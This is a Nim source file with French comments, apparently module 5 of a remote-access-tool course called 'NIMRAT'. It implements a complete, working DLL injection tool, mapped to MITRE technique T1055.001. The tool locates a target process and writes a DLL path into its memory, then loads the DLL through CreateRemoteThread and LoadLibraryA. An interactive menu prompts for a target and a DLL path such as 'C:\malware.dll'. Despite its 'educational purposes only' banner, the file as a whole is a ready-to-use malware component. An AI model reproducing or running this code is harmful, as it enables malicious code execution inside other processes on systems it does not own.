# ============================================================================
# MODULE 5 : DLL INJECTION
# ============================================================================
# Description : Injection de DLL dans un processus cible
# Difficulté  : ⭐⭐⭐⭐⭐ Expert
# Prérequis   : Droits administrateur, winim library
# Technique   : MITRE ATT&CK T1055.001 (Process Injection - DLL)
# ============================================================================

import winim/lean
import os, strutils

# ----------------------------------------------------------------------------
# FONCTION : Trouver le PID d'un processus par nom
# ----------------------------------------------------------------------------
proc findProcessPID(processName: string): DWORD =
  ## Recherche le PID d'un processus par son nom
  
  let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
  if snapshot == INVALID_HANDLE_VALUE:
    echo "[-] Failed to create snapshot"
    return 0
  
  var pe: PROCESSENTRY32
  pe.dwSize = sizeof(PROCESSENTRY32).DWORD
  var foundPID: DWORD = 0
  
  if Process32First(snapshot, addr pe) != 0:
    while true:
      let exeName = $cast[cstring](addr pe.szExeFile[0])
      if exeName.toLowerAscii() == processName.toLowerAscii():
        foundPID = pe.th32ProcessID
        break
      if Process32Next(snapshot, addr pe) == 0:
        break
  
  CloseHandle(snapshot)
  return foundPID

# ----------------------------------------------------------------------------
# FONCTION : Injecter une DLL dans un processus
# ----------------------------------------------------------------------------
proc injectDLL(targetPID: DWORD, dllPath: string): bool =
  ## Injecte une DLL dans le processus cible
  
  echo "[*] Target PID: ", targetPID
  echo "[*] DLL Path: ", dllPath
  
  if not fileExists(dllPath):
    echo "[-] DLL not found: ", dllPath
    return false
  
  # 1. Ouvrir le processus cible
  echo "[*] Opening target process..."
  let hProcess = OpenProcess(
    PROCESS_CREATE_THREAD or PROCESS_QUERY_INFORMATION or 
    PROCESS_VM_OPERATION or PROCESS_VM_WRITE or PROCESS_VM_READ,
    FALSE,
    targetPID
  )
  
  if hProcess == 0:
    echo "[-] Failed to open process (Error: ", GetLastError(), ")"
    echo "[-] Try running as Administrator"
    return false
  
  echo "[+] Process opened successfully"
  
  # 2. Allouer de la mémoire
  let dllPathSize = SIZE_T((len(dllPath) + 1) * sizeof(char))
  
  echo "[*] Allocating memory in target process..."
  let remoteMem = VirtualAllocEx(
    hProcess, nil, dllPathSize,
    MEM_COMMIT or MEM_RESERVE,
    PAGE_READWRITE
  )
  
  if remoteMem == nil:
    echo "[-] Failed to allocate memory"
    CloseHandle(hProcess)
    return false
  
  echo "[+] Memory allocated at: 0x", toHex(cast[int](remoteMem))
  
  # 3. Écrire le chemin de la DLL
  echo "[*] Writing DLL path to remote memory..."
  var bytesWritten: SIZE_T
  
  if WriteProcessMemory(
    hProcess, remoteMem,
    unsafeAddr dllPath[0],
    dllPathSize,
    addr bytesWritten
  ) == 0:
    echo "[-] Failed to write memory"
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE)
    CloseHandle(hProcess)
    return false
  
  echo "[+] Wrote ", bytesWritten, " bytes"
  
  # 4. Obtenir LoadLibraryA
  echo "[*] Getting LoadLibraryA address..."
  let kernel32 = GetModuleHandleA("kernel32.dll")
  let loadLibAddr = GetProcAddress(kernel32, "LoadLibraryA")
  
  if loadLibAddr == nil:
    echo "[-] Failed to get LoadLibraryA"
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE)
    CloseHandle(hProcess)
    return false
  
  echo "[+] LoadLibraryA at: 0x", toHex(cast[int](loadLibAddr))
  
  # 5. Créer thread distant
  echo "[*] Creating remote thread..."
  var threadId: DWORD
  let hThread = CreateRemoteThread(
    hProcess, nil, 0,
    cast[LPTHREAD_START_ROUTINE](loadLibAddr),
    remoteMem, 0,
    addr threadId
  )
  
  if hThread == 0:
    echo "[-] Failed to create thread"
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE)
    CloseHandle(hProcess)
    return false
  
  echo "[+] Thread created (ID: ", threadId, ")"
  
  WaitForSingleObject(hThread, INFINITE)
  
  CloseHandle(hThread)
  VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE)
  CloseHandle(hProcess)
  
  echo "[+] DLL injected successfully!"
  return true

# ----------------------------------------------------------------------------
# FONCTION : Lister les processus
# ----------------------------------------------------------------------------
proc listProcesses() =
  echo "\n" & "=" .repeat(60)
  echo "RUNNING PROCESSES"
  echo "=" .repeat(60)
  
  let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
  var pe: PROCESSENTRY32
  pe.dwSize = sizeof(PROCESSENTRY32).DWORD
  
  if Process32First(snapshot, addr pe) != 0:
    echo "PID\t\tProcess Name"
    echo "-" .repeat(60)
    while true:
      let exeName = $cast[cstring](addr pe.szExeFile[0])
      echo pe.th32ProcessID, "\t\t", exeName
      if Process32Next(snapshot, addr pe) == 0:
        break
  
  CloseHandle(snapshot)
  echo "=" .repeat(60) & "\n"

# ============================================================================
# MAIN
# ============================================================================
when isMainModule:
  echo "\n" & "=" .repeat(60)
  echo "  NIMRAT - DLL Injection Module"
  echo "  Educational purposes only - v1.0"
  echo "=" .repeat(60) & "\n"
  
  echo "Options:"
  echo "  1) Inject DLL into process by name"
  echo "  2) Inject DLL into process by PID"
  echo "  3) List running processes"
  echo "  4) Exit"
  echo ""
  
  stdout.write("Choose option [1-4]: ")
  let choice = readLine(stdin)
  
  case choice
  of "1":
    echo ""
    stdout.write("Target process name (e.g., notepad.exe): ")
    let processName = readLine(stdin)
    stdout.write("DLL path (e.g., C:\\malware.dll): ")
    let dllPath = readLine(stdin)
    
    echo "\n[*] Searching for process: ", processName
    let pid = findProcessPID(processName)
    
    if pid == 0:
      echo "[-] Process not found"
    else:
      echo "[+] Found PID: ", pid
      echo ""
      if injectDLL(pid, dllPath):
        echo "\n[+] Success!"
      else:
        echo "\n[-] Failed"
  
  of "2":
    echo ""
    stdout.write("Target PID: ")
    let pidStr = readLine(stdin)
    let pid = DWORD(parseInt(pidStr))
    stdout.write("DLL path: ")
    let dllPath = readLine(stdin)
    echo ""
    if injectDLL(pid, dllPath):
      echo "\n[+] Success!"
    else:
      echo "\n[-] Failed"
  
  of "3":
    listProcesses()
  
  of "4":
    echo "\n[*] Exiting..."
  
  else:
    echo "\n[-] Invalid choice"
  
  echo ""
